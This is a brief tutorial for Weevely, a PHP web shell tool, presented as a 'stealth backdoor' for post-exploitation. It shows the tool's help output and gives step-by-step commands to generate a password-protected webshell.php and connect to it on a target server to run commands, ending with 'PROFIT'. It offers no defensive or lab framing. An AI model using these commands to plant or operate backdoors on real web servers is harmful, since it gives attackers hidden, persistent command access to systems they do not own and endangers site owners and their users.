Weevely is a stealth PHP web shell that simulate telnet-like connection. It is an essential tool for web application post exploitation, and can be used as stealth backdoor or as a web shell to manage legit web accounts, even free hosted ones.

`root@kali:~# weevely -h`
`usage: weevely [-h] {terminal,session,generate} ...`

`positional arguments:`
  `{terminal,session,generate}`
    `terminal            Run terminal or command on the target`
    `session             Recover an existing session`
    `generate            Generate new agent`

`optional arguments:`
  `-h, --help            show this help message and exit`

Step 1-
generate php file, uk for the webshell.

`weevely generate password webshell.php`

Step 2- 
Connect to the terminal. 
`weevely terminal http://ip/path/to/webshell.php password`

Step 3-
PROFIT.
ctrl+c to exit
